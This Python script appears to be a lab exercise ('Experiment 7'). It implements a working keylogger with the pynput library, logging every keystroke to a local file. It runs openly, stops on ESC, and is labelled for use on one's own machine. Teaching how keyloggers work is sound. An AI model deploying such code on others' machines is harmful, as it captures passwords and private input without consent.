#!/usr/bin/env python3
# Experiment 7 - Keylogger (Method A: pynput)
# Use on an X11 session (no root needed). Educational use on your OWN machine only.
#
# Install:  pip install pynput
# Run:      python3 experiment7_keylogger_pynput.py
#
# Check your session type first:  echo $XDG_SESSION_TYPE
#   x11     -> use this (Method A)
#   wayland -> use Method B (the keyboard-library version) instead

from pynput import keyboard

LOG_FILE = "keystrokes.log"

def on_press(key):
    if key == keyboard.Key.esc:      # ESC stops the logger (on X11)
        return False                 # returning False stops the listener
    try:
        char = key.char              # normal character keys
    except AttributeError:
        char = f"[{key}]"            # special keys (space, enter, shift...)
    with open(LOG_FILE, "a") as f:
        f.write(char)

listener = keyboard.Listener(on_press=on_press)
listener.start()
print("Logging to", LOG_FILE, "- press ESC or Ctrl+C to stop")
try:
    listener.join()
except KeyboardInterrupt:            # Ctrl+C always works
    listener.stop()
    print("\nStopped.")
